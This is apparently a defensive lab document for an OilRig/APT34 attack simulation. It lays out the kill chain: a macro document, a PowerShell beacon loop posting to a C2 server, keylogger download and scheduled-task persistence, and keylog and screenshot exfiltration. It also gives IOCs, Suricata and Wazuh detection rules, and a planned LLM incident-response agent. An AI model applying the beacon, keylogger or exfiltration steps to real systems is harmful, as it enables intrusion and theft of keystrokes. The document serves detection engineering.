# OilRig/APT34 Attack Simulation — Defensive Context

**Last updated:** 2026-04-09 — reflects deployed detection rules, simulation findings,
confirmed victim details from Wazuh archives, and IR agent architecture decisions.

---

## Lab Topology

| Host | IP | Role |
|------|----|------|
| Kali (attacker) | 192.168.30.10 | C2 server, file server, orchestrator |
| WIN10-VICTIM | 192.168.20.10 | Domain-joined Windows 10 workstation |
| Windows Server DC | 192.168.10.10 | Domain controller, corp.local |
| Ubuntu router (this machine) | 192.168.1.1 | Gateway, Wazuh manager, Suricata, IR agent |

**Confirmed victim details from live Wazuh archives:**
- Wazuh agent name: `Workstation1` (agent ID: 002)
- Victim hostname: `DESKTOP-K795F9K`
- Domain: `corp.local` (NETBIOS: `CORP`)
- Admin user: `CORP\Administrator`
- Victim IP confirmed in archives: `192.168.20.10`

---

## Attack Kill Chain — Phase by Phase

### Phase 0: Setup (Kali)

```bash
cd /home/kali/AttackScript
./setup.sh              # Creates venv, installs deps, extracts AutoHotkey to keylogger_package/module.exe
source venv/bin/activate
python run_simulation.py  # Master menu-driven orchestrator
```

### Phase 1: Craft Malicious Document (Menu Option 3)

**Script:** `craft_payload.py`

1. Generates `payloads/Apply_Form.docm` — a Word document with social engineering text:
   *"Please enable macros to complete this form. Click 'Enable Content' when prompted."*
2. Generates `payloads/Apply_Form_macro.bas` — the VBA macro source

**VBA Macro Behavior (OilRig/APT34 style):**

**`Document_Open()`:**
- Creates hidden directory: `C:\Users\<user>\AppData\Local\Microsoft\Windows\Update`
- Drops three files into that directory:
  - `Script.ps1` — PowerShell beacon loop (see C2 section)
  - `temp.ps1` — placeholder relay file
  - `Updater.vbs` — VBScript launcher: `wscript.exe "<UpdateDir>\Updater.vbs"` which runs the beacon
- Launches `Script.ps1` immediately via `WScript.Shell.Run`

**`Document_Close()`:**
- Registers a scheduled task named `"WindowsUpdate"` via Schedule.Service COM object
- Task XML: TimeTrigger with PT10M (10-minute) repetition interval, Hidden=true
- Action: `wscript.exe "<UpdateDir>\Updater.vbs"` → relaunches the beacon
- This is the persistence mechanism

**ATT&CK:** T1204.002, T1059.001, T1059.005, T1053.005, T1547.001

**Payload delivery:** Temporary HTTP server on port 8083. Victim downloads `Apply_Form.docm`,
enables macros, macro triggers on open/close.

### Phase 2: Start C2 + File Server (Menu Options 1 & 2)

#### C2 Server — `c2_server.py` (port 8080)

**Architecture:**
- Flask HTTP server on `0.0.0.0:8080`
- Per-victim state machine: `IDLE → COMMAND_SENT → AWAITING_RESULT → IDLE`
- One-command-at-a-time enforcement (returns 409 if victim is busy)
- All session logs written to `sessions/<hostname>.log`

**Endpoints:**
| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/beacon` | POST | Victim check-in; accepts `hostname`, `user`, `ip` via form or raw text; returns base64-encoded command |
| `/result` | POST | Victim posts command output; hostname via header or form field |
| `/queue` | POST | **Localhost only (127.0.0.1)** — operator queues a command for a victim by hostname |
| `/status` | GET | Returns JSON of all known victims, their states, IP, last seen |

**Beacon Loop (PowerShell — embedded in `Script.ps1`):**
```powershell
$C2 = "http://192.168.30.10:8080"
while ($true) {
    $body = "hostname=$hostname&user=$username&ip=$ip"
    $response = Invoke-WebRequest -Uri "$C2/beacon" -Method POST -Body $body
    # If C2 returned a base64 command, decode and execute via temp.ps1
    # POST result back to /result
    Start-Sleep -Seconds 10
}
```

**Beacon interval:** 10 seconds  
**C2-to-victim command delivery:** Base64-encoded in the `/beacon` response body  
**Victim-to-C2 result delivery:** Raw text POST to `/result` with hostname header

#### File Server — `file_server.py` (dual port)

| Port | Purpose |
|------|---------|
| 8081 | Serves `keylogger_package/` directory for ingress tool transfer (T1105) |
| 8082 | Exfiltration upload receiver — accepts base64-encoded POSTs, saves to `exfil_received/` |

### Phase 3: Discovery (Menu Option 4)

**Script:** `run_discovery.py`

Sends 12 discovery commands one at a time via C2 `/queue`:

| # | Technique | Command |
|---|-----------|---------|
| 1 | T1082 System Information | `wmic logicaldisk` |
| 2 | T1057 Process Discovery | `Get-Process` |
| 3 | T1518.001 Security Software | `Get-Service -Name WinDefend` |
| 4 | T1033 System Owner | `whoami` |
| 5 | T1087.001 Local Accounts | `net user` |
| 6 | T1069.002 Domain Groups | `net group /domain` |
| 7 | T1069.001 Local Admins | `net localgroup administrators` |
| 8 | T1124 System Time | `time /t` |
| 9 | T1124 System Time | `tzutil /g` |
| 10 | T1016 Network Config | `tracert 192.168.10.10` (DC IP) |
| 11 | T1124 System Time | `Get-Date` |
| 12 | T1087.002 Domain Accounts | LDAP DirectorySearcher query for all domain users |

### Phase 4: Deploy Keylogger (Menu Option 5)

**Script:** `drop_keylogger.py`

Deploys the keylogger package via 7 sequential C2 commands:

1. Create directory: `C:\Users\Public\module`
2. Download `module.ahk` from `http://192.168.30.10:8081/module.ahk`
3. Download `module.exe` from `http://192.168.30.10:8081/module.exe`
4. Download `readKey.ps1` from `http://192.168.30.10:8081/readKey.ps1`
5. Write scheduled task XML to `C:\Users\Public\module\task.xml`
6. Create scheduled task: `schtasks /create /tn "MicrosoftEdgeUpdateTaskMachineUC" /xml "C:\Users\Public\module\task.xml" /f`
7. Run the task: `schtasks /run /tn "MicrosoftEdgeUpdateTaskMachineUC"`

**Scheduled Task XML (`MicrosoftEdgeUpdateTaskMachineUC`):**
- LogonTrigger (runs on user login)
- Action 1: `C:\Users\Public\module\module.exe C:\Users\Public\module\module.ahk`
- Action 2: `powershell -ExecutionPolicy Bypass -File "C:\Users\Public\module\readKey.ps1"`
- Hidden=false, LeastPrivilege

**Keylogger (`module.ahk`) — AutoHotkey v1:**
- Uses `OnMessage` hook for WM_KEYDOWN (0x0100) and WM_SYSKEYDOWN (0x0104)
- Uses `#InstallKeybdHook` for reliable low-level key capture
- Flushes buffer every 60 seconds to `C:\Users\Public\module\logFileuyovaqv.bin`
- XOR-encodes each byte with key `0x5A` before writing

**XOR Decoder (`readKey.ps1`):**
- Reads `logFileuyovaqv.bin`, XORs each byte with `0x5A` to recover plaintext
- Writes decoded output to `logFileuyovaqv.txt`

### Phase 5: Exfiltration (Menu Option 6)

**Script:** `run_exfil.py`

4 sequential steps:

1. **Compress:** `makecab C:\Users\Public\module\logFileuyovaqv.bin $env:TEMP\logFileuyovaqv.cab`
2. **Upload keylog:** Read CAB file, base64-encode, POST to `http://192.168.30.10:8082/upload` with header `filename=logFileuyovaqv.cab`
3. **Screenshot + upload:** Uses `System.Windows.Forms.Screen` and `System.Drawing` to capture screenshot, saves to `C:\Users\Public\module\screenshot.png`, base64-encodes, POSTs to same upload endpoint with header `filename=screenshot.png`
4. **Cleanup:** Removes temp CAB, `C:\Users\Public\u.zip`, `C:\Users\Public\u.xml`, screenshot

**Exfil received files stored in:** `AttackScript/exfil_received/`

**Note:** The screenshot is captured entirely within an existing PowerShell process (no new
process spawn). Sysmon EID 1 will NOT fire for this step — detection relies on Suricata
(large base64 POST) and EID 11 (file create for screenshot.png).

### Phase 6: Cleanup

**Script:** `cleanup_victim.ps1` (run ON the victim)

Deletes:
- Scheduled tasks: `WindowsUpdate`, `MicrosoftEdgeUpdateTaskMachineUC`
- Processes: `module`, `AutoHotkey`, `wscript`, related powershell
- Directory `C:\Users\<user>\AppData\Local\Microsoft\Windows\Update`
- Directory `C:\Users\Public\module`
- Temp files

---

## Network IOCs

| Indicator | Value |
|----------|-------|
| Attacker IP | 192.168.30.10 |
| C2 port | 8080/tcp |
| File server (tool delivery) | 8081/tcp |
| Exfil upload receiver | 8082/tcp |
| Payload HTTP server | 8083/tcp (temporary) |
| Beacon interval | 10 seconds |
| C2 protocol | HTTP POST to `/beacon` and `/result` |
| Beacon body format | `hostname=<name>&user=<user>&ip=<ip>` |

### Artifact File Paths on Victim

| Path | Purpose |
|------|---------|
| `C:\Users\<user>\AppData\Local\Microsoft\Windows\Update\Script.ps1` | Beacon loop |
| `C:\Users\<user>\AppData\Local\Microsoft\Windows\Update\temp.ps1` | Command relay |
| `C:\Users\<user>\AppData\Local\Microsoft\Windows\Update\Updater.vbs` | VBS launcher |
| `C:\Users\Public\module\module.ahk` | AHK keylogger script |
| `C:\Users\Public\module\module.exe` | AutoHotkey runtime |
| `C:\Users\Public\module\readKey.ps1` | XOR decoder |
| `C:\Users\Public\module\task.xml` | Scheduled task XML |
| `C:\Users\Public\module\logFileuyovaqv.bin` | XOR-encoded keylog |
| `C:\Users\Public\module\logFileuyovaqv.txt` | Decoded keylog (after readKey.ps1 runs) |

### Scheduled Task Names

| Task Name | Trigger | Purpose |
|-----------|---------|---------|
| `WindowsUpdate` | TimeTrigger PT10M | Relaunches beacon via Updater.vbs |
| `MicrosoftEdgeUpdateTaskMachineUC` | LogonTrigger | Relaunches keylogger |

### Crypto IOCs

- Keylogger XOR key: `0x5A`
- Keylog file name: `logFileuyovaqv.bin`
- CAB archive name: `logFileuyovaqv.cab`
- Screenshot file name: `screenshot.png`

---

## ATT&CK Matrix (Full)

| Phase | Technique ID | Name |
|-------|-------------|------|
| Initial Access | T1204.002 | User Execution: Malicious File |
| Execution | T1059.001 | PowerShell |
| Execution | T1059.005 | Visual Basic |
| Persistence | T1053.005 | Scheduled Task |
| Persistence | T1547.001 | Registry Run Keys / Startup Folder |
| C2 | T1071.001 | Application Layer Protocol: Web |
| C2 | T1571 | Non-Standard Port |
| Discovery | T1082 | System Information Discovery |
| Discovery | T1057 | Process Discovery |
| Discovery | T1518.001 | Security Software Discovery |
| Discovery | T1033 | System Owner/User Discovery |
| Discovery | T1087.001 | Account Discovery: Local Account |
| Discovery | T1087.002 | Account Discovery: Domain Account |
| Discovery | T1069.001 | Permission Groups: Local Groups |
| Discovery | T1069.002 | Permission Groups: Domain Groups |
| Discovery | T1124 | System Time Discovery |
| Discovery | T1016 | System Network Configuration |
| Collection | T1056.001 | Input Capture: Keylogging |
| Collection | T1113 | Screen Capture |
| Ingress | T1105 | Ingress Tool Transfer |
| Collection | T1560.001 | Archive via Utility (makecab) |
| Exfiltration | T1041 | Exfiltration Over C2 Channel |
| Defense Evasion | T1070.004 | Indicator Removal: File Deletion |
| Defense Evasion | T1036.004 | Masquerading: Masquerade Task Name |
| Defense Evasion | T1036.005 | Masquerading: Match Legitimate Name |
| Defense Evasion | T1027 | Obfuscated Files or Information |

---

## Deployed Detection Rules

### Suricata Local Rules — `/var/lib/suricata/rules/local.rules`

**Design principles (refactored 2026-04-09):**
- All rules use `$HOME_NET any -> any any` — no hardcoded attacker IP
- All `msg:` fields start with `APT34` so Wazuh rule 100160 can chain them
- Focus on TTP behavior, not specific filenames or IPs
- SID range: 2000001–2000099

| SID | Description | ATT&CK | Detection Basis |
|-----|-------------|--------|-----------------|
| 2000001 | APT34 BEACON body pattern hostname=&user=&ip= | T1071.001 | POST body content match |
| 2000002 | APT34 BEACON POST to /beacon endpoint | T1071.001 | URI startswith |
| 2000003 | APT34 C2 result posted to /result endpoint | T1071.001 | URI startswith |
| 2000004 | APT34 C2 COMMAND endpoint (/command /task /queue) | T1071.001 | URI pcre |
| 2000010 | APT34 EXFIL UPLOAD POST to /upload endpoint | T1041 | URI pcre |
| 2000011 | APT34 EXFIL large base64-encoded POST body | T1041 | body `==` + Content-Length ≥5 digits |
| 2000012 | APT34 EXFIL filename header references archive/binary | T1041 | header filename pcre (.cab/.zip/.rar/.7z/etc) |
| 2000013 | APT34 EXFIL screenshot/image uploaded via POST | T1113 | header filename pcre (.png/.jpg/etc) |
| 2000020 | APT34 TOOL DOWNLOAD .ahk fetched over HTTP | T1105 | URI content `.ahk` |
| 2000021 | APT34 TOOL DOWNLOAD .ps1 fetched over HTTP | T1105 | URI pcre |
| 2000022 | APT34 TOOL DOWNLOAD script (.vbs/.hta/.bat/.js/.wsf) | T1105 | URI pcre |
| 2000023 | APT34 TOOL DOWNLOAD PE executable (.exe/.dll) | T1105 | URI pcre |
| 2000024 | APT34 PAYLOAD DELIVERY macro-enabled Office document | T1566.001 | URI pcre (.docm/.xlsm/etc) |
| 2000030 | APT34 C2 PowerShell User-Agent | T1071.001 | user_agent pcre WindowsPowerShell |
| 2000031 | APT34 C2 LOLBin User-Agent (BITS/CertUtil/curl/wget) | T1105 | user_agent pcre |
| 2000032 | APT34 C2 HTTP POST with missing User-Agent header | T1071.001 | header_names negation |
| 2000040 | APT34 C2 HTTP on non-standard port | T1571 | port `![80,8080,8443]` + POST |
| 2000060 | APT34 DISCOVERY ICMP echo (tracert/host discovery) | T1016 | ICMP type 8, threshold 3/30s |

**All 18 rules confirmed firing during simulation runs.**

Wazuh reads Suricata EVE alerts and fires rule 86601 on any Suricata alert event. Custom rules
100160–100163 chain off 86601 and filter on the `APT34`/`OILRIG` signature prefix.

---

### Wazuh Custom Rules — `/var/ossec/etc/rules/local_rules.xml`

**Design principles (deployed 2026-04-09):**
- Rule range: 100101–100190
- Group: `oilrig,apt34,attack_simulation,oilrig_ttp`
- No hardcoded attacker IP or specific filenames — all TTP/behavior focused
- Use `if_group>sysmon_event1` for EID 1, `if_group>sysmon_event_11` for EID 11,
  `if_group>sysmon_event_13` for EID 13
- Use `pcre2` field matching with double-backslash paths (`\\\\` in XML = `\\` in regex = one `\` in pcre match)
- Use `win.eventdata.originalFileName` (PE internal name) for binary identity — more reliable than `image` path

**Key pcre2 path format:**  
Wazuh stores Windows paths with double backslashes: `C:\\Users\\Public\\...`  
XML pattern `\\\\` → pcre2 receives `\\\\` → matches two literal backslashes (one path separator).  
Alternation patterns like `\\(powershell|pwsh)\.exe` work; simple `\\powershell\.exe` may not — use `originalFileName` instead.

#### Process Creation Rules (Sysmon EID 1 — `if_group>sysmon_event1`)

| Rule ID | Level | Description | ATT&CK | Status |
|---------|-------|-------------|--------|--------|
| 100101 | 12 | Office process spawned script host/LOLBin (macro execution) | T1204.002, T1059 | ✓ Fires |
| 100102 | 12 | PowerShell executing .ps1 from user AppData | T1059.001, T1547.001 | ✓ Fires |
| 100103 | 12 | wscript/cscript running .vbs/.js from AppData | T1059.005, T1547.001 | ✓ Fires |
| 100104 | 11 | PowerShell with -EncodedCommand flag | T1059.001, T1027 | ✓ Rule correct; sim doesn't use -enc |
| 100105 | 13 | schtasks /create /xml (task imported from XML file) | T1053.005, T1036.004 | ✓ Fires |
| 100106 | 12 | schtasks /create with masquerading system-update-like name | T1053.005, T1036.004 | ✓ Fires |
| 100107 | 12 | PowerShell Invoke-WebRequest / iwr (file download) | T1105, T1059.001 | ✓ Fires |
| 100108 | 13 | Process launched with .ahk script argument | T1056.001, T1059 | ✓ Fires |
| 100109 | 9 | Discovery command (whoami/net/tracert/ipconfig/wmic) spawned by script interpreter | T1082, T1087, T1016, T1033 | ✓ Fires (35x per run) |
| 100110 | 12 | Archive utility (makecab/7z/rar) spawned by script interpreter | T1560.001, T1074.001 | ✓ Rule correct; makecab cmdLine is empty in Sysmon — fires on parentImage+image match only |
| 100111 | 12 | PowerShell LDAP/DirectorySearcher domain enumeration | T1087.002, T1018 | ✓ Fires |
| 100112 | 12 | PowerShell screen capture via System.Drawing/CopyFromScreen | T1113, T1059.001 | ⚠ No EID 1 fires — screenshot runs in-process, not as new spawn |
| 100113 | 10 | schtasks /run invoked by script interpreter | T1053.005 | ✓ Fires |
| 100114 | 11 | Executable launched from user-writable path (Users\Public, ProgramData, AppData) | T1036.005, T1059 | ✓ Fires |

#### Network Connection Rules (Sysmon EID 3 — `if_group>sysmon_event3`)

| Rule ID | Level | Description | ATT&CK | Status |
|---------|-------|-------------|--------|--------|
| 100120 | 11 | Script interpreter/LOLBin made outbound connection | T1071.001, T1105 | ✗ BROKEN — EID 3 rules never fire in Wazuh (known unresolved issue) |
| 100121 | 13 | Script interpreter connected on non-standard port | T1571, T1071.001 | ✗ BROKEN — same EID 3 issue |

**EID 3 issue:** No custom rule using `if_group>sysmon_event3` or `if_sid>61605` fires even with
no field conditions. 22+ EID 3 events confirmed in archives. Root cause unknown. Network detection
is covered by Suricata rules (100160/100162) instead — do not rely on 100120/100121.

#### File Create Rules (Sysmon EID 11 — `if_group>sysmon_event_11`)

| Rule ID | Level | Description | ATT&CK | Status |
|---------|-------|-------------|--------|--------|
| 100130 | 12 | Script/shortcut artifact (.ps1/.vbs/.bat/.js/.hta) written to user AppData | T1547.001, T1059 | ✓ Fires (15x per run) |
| 100131 | 13 | AutoHotkey script file (.ahk) created on disk | T1056.001, T1105 | ✓ Fires |
| 100132 | 12 | Executable dropped in Users\Public or ProgramData | T1105, T1036.005 | ✓ Rule correct |
| 100133 | 12 | Archive file (.cab/.zip/.rar) staged in temp/public by script interpreter | T1560.001, T1074.001 | ✓ Rule correct |
| 100134 | 10 | XML file written by script interpreter | T1053.005 | ✓ Fires |

#### Registry Rules (Sysmon EID 13 — `if_group>sysmon_event_13`)

| Rule ID | Level | Description | ATT&CK | Status |
|---------|-------|-------------|--------|--------|
| 100140 | 11 | Scheduled task registry key created (TaskCache\Tree) | T1053.005, T1112 | ✓ Fires (42x per run) |
| 100141 | 12 | Registry Run/RunOnce key modified | T1547.001 | ✓ Rule correct |

#### File Deletion / Indicator Removal (Sysmon EID 23/26 — `if_sid>61600`)

| Rule ID | Level | Description | ATT&CK | Status |
|---------|-------|-------------|--------|--------|
| 100150 | 11 | Script interpreter deleted artifact from temp/public path | T1070.004 | ✓ Rule correct; fires on EID 23/26 events |

#### Suricata Correlation Rules (parent: Wazuh 86601)

| Rule ID | Level | Description | ATT&CK | Status |
|---------|-------|-------------|--------|--------|
| 100160 | 12 | Suricata APT34/OILRIG TTP signature (base catch-all) | T1071.001 | ✓ Fires (thousands per run) |
| 100161 | 14 | Suricata detected exfiltration traffic (EXFIL/UPLOAD/ARCHIVE in sig) | T1041, T1567 | ✓ Fires |
| 100162 | 13 | Suricata detected C2 beacon traffic (BEACON/C2/COMMAND in sig) | T1071.001 | ✓ Fires (most frequent) |
| 100163 | 13 | Suricata detected tool/payload download (TOOL/DOWNLOAD/INGRESS in sig) | T1105 | ✓ Fires |

#### Correlation Rule

| Rule ID | Level | Description | Throttle | Status |
|---------|-------|-------------|----------|--------|
| 100190 | 15 | OilRig correlation: 4+ TTP indicators on same host in 10 min | frequency=4, timeframe=600, ignore=600, same_source_ip | ✓ Fires (~8x per run after throttle) |

**Important:** Rule 100190 without `ignore="600"` fires 1000+ times per simulation due to the high
volume of Suricata beacon alerts (one every 10s). The `ignore="600"` throttle is mandatory.

---

## Wazuh Infrastructure Details

**API endpoint:** `https://127.0.0.1:55000`  
**Auth:** JWT token — POST `/security/user/authenticate` with Basic auth → Bearer token  
**SSL:** Self-signed cert — all requests use `verify=False`  
**Token expiry:** Tokens expire; implement auto-refresh on 401 response  

**Key API queries:**
```
GET /alerts?q=agent.name=Workstation1&sort=-timestamp&limit=50
GET /alerts?q=rule.id=100160,100162&sort=-timestamp&limit=100
GET /agents
POST /active-response  (body: {"command": "kill-proc", "arguments": ["module.exe"], "alert": {...}})
```

**Archive logs:** `/var/ossec/logs/archives/archives.json` — ALL events (rule fired or not)  
**Alert logs:** `/var/ossec/logs/alerts/alerts.json` — only events where rule.level >= threshold  
**EVE JSON:** `/var/log/suricata/eve.json` — ~1.1 GB; always seek from end, never read full file  

**Wazuh logtest limitation:** `wazuh-logtest` uses `json` decoder, not `windows_eventchannel`.
Sysmon rules (which require `if_group>sysmon_event1` etc.) do NOT fire in logtest even when fed
real Sysmon events. Test rule patterns by checking live archives or confirmed firing rule counts.
Use logtest only for non-Sysmon rules (Suricata, auth events, etc.).

---

## Wazuh Sysmon Event Group Reference

| Sysmon EID | Wazuh Group Set | Parent Rule | Notes |
|-----------|----------------|-------------|-------|
| EID 1 (Process Create) | `sysmon_event1` | 61603 | Use `if_group>sysmon_event1` |
| EID 3 (Network Connection) | `sysmon_event3` | 61605 | BROKEN — custom rules never fire |
| EID 11 (File Create) | `sysmon_event_11` | 61611 | Use `if_group>sysmon_event_11` |
| EID 13 (Registry Value Set) | `sysmon_event_13` | 61613 | Use `if_group>sysmon_event_13` |
| EID 23/26 (File Delete) | (none set) | 61600 | Use `if_sid>61600` + `win.system.eventID` pcre2 field |

---

## Wazuh Field Format Reference

When writing pcre2 patterns for Windows event fields:

- **Path fields** (`win.eventdata.image`, `win.eventdata.targetFilename`, etc.) store paths with
  **double backslashes** as separators: `C:\\Users\\Public\\module\\module.exe`
- **XML pattern** `\\\\` → pcre2 pattern `\\\\` → matches two literal backslashes → matches one
  Windows path separator correctly
- **Use `originalFileName`** for binary identity (PE internal name, e.g., `PowerShell.EXE`) — more
  robust than matching `image` path which can change with renames or WoW64 variants
- **Alternation** `(?i)\\(powershell|pwsh)\.exe` works (pcre2 positions at second backslash of `\\`)
- **Simple suffix** `\\powershell\.exe` can fail — prefer `originalFileName` or alternation patterns

---

## Containment Response

The IR agent has two containment actions:

**1. Network isolation via nftables (router, localhost SSH):**
```bash
# Block all traffic from victim except to this router (192.168.1.1)
nft insert rule inet filter FORWARD ip saddr 192.168.20.10 ip daddr != 192.168.1.1 drop

# Lift isolation (find handle first):
nft list chain inet filter FORWARD
nft delete rule inet filter FORWARD handle <N>
```

**2. Wazuh active response — kill process on endpoint:**
```
POST /active-response
Body: {"command": "kill-proc", "arguments": ["module.exe"], "alert": {"data": {"win": ...}}}
```

**Mandatory pre-condition:** Response agent MUST write `/home/ubuntu/ir-agent/reports/response_<timestamp>.json`
BEFORE executing any containment action. This file serves as the audit trail.

---

## IR Agent Architecture (Planned — `~/ir-agent/`)

**Framework:** LangGraph + direct OpenAI SDK (not CrewAI — see design decision below)

**Rationale for LangGraph over CrewAI:**
- Security IR requires deterministic, auditable control flow — LangGraph's explicit state machine
  guarantees this
- CrewAI has had breaking changes across versions and "magic" orchestration that's hard to debug
- LangGraph gives explicit conditional edges (e.g., if triage fails → human escalation node)
- Direct OpenAI SDK calls give full control over multi-LLM fallback chains

**Pipeline flow:**
```
Wazuh Poll (30s) → Pre-filter by rule ID (Python, no LLM) → IR Pipeline
    │
    ├─ Node 1: INGESTION  (Fast LLM — Gemini Flash via OpenRouter)
    │   Extracts: host, rule_id, severity, source_ip, escalate bool
    │
    ├─ Node 2: ENRICHMENT  (Mid LLM — Gemma 4 31b via OpenRouter)
    │   Calls: WazuhAPI.get_alerts_by_host(last_n=50) + suricata_query.get_alerts_for_ip()
    │   Builds: mini-timeline, kill-chain phase identification
    │
    ├─ Node 3: TRIAGE  (Heavy LLM — DeepSeek v3.2 via OpenRouter)
    │   Context: contents of info/context.md injected as system prompt
    │   Output: confirmed bool, confidence 0-100, severity_score 1-10, mitre_techniques[]
    │
    ├─ Node 4: RESPONSE  (Heavy LLM — DeepSeek v3.2)  [only if confirmed AND severity >= 6]
    │   MUST write response_<ts>.json FIRST before any SSH command
    │   Actions: isolate_network | kill_process | observe_only
    │
    └─ Node 5: REPORTING  (Mid LLM — Gemma 4 31b)
        Writes: reports/hunt_<ts>_<host>.json + .md
```

**LLM fallback chains:**
```
Fast:  openrouter/google/gemini-2.5-flash-lite-preview  → openrouter/google/gemma-4-26b-a4b-it:free
Mid:   openrouter/google/gemma-4-31b-it:free            → openrouter/google/gemma-4-26b-a4b-it:free
Heavy: openrouter/deepseek/deepseek-v3.2               → openrouter/google/gemma-4-31b-it
```

**Key constraints:**
- `DRY_RUN=true` (default) — containment never executes unless explicitly disabled
- Gemini Flash: 15 RPM, 1000 req/day — pre-filter before any LLM call
- Suricata EVE is 1.1 GB — always seek from end, store offset in `/tmp/ir_agent_eve_offset.txt`
- All API keys from `~/ir-agent/config/.env` via python-dotenv, never hardcoded

**Hunting rule IDs monitored** (from `~/ir-agent/config/hunting_rules.yaml`):
100101, 100102, 100103, 100104, 100105, 100106, 100107, 100108, 100109, 100110,
100111, 100112, 100113, 100114, 100130, 100131, 100132, 100133, 100134, 100140,
100141, 100150, 100160, 100161, 100162, 100163, 100190

---

## Key Documentation References

- Based on DFIR Report: ["Collect, Exfiltrate, Sleep, Repeat"](https://thedfirreport.com/2023/02/06/collect-exfiltrate-sleep-repeat/) (2023-02-06)
- Simulates OilRig/APT34 intrusion chain
- Attack source code: `/home/kali/AttackScript/` on Kali VM
- Operator runbook: `~/ir-agent/info/README.md`
- Wazuh custom rules: `/var/ossec/etc/rules/local_rules.xml`
- Suricata custom rules: `/var/lib/suricata/rules/local.rules`
- IR agent project: `~/ir-agent/`
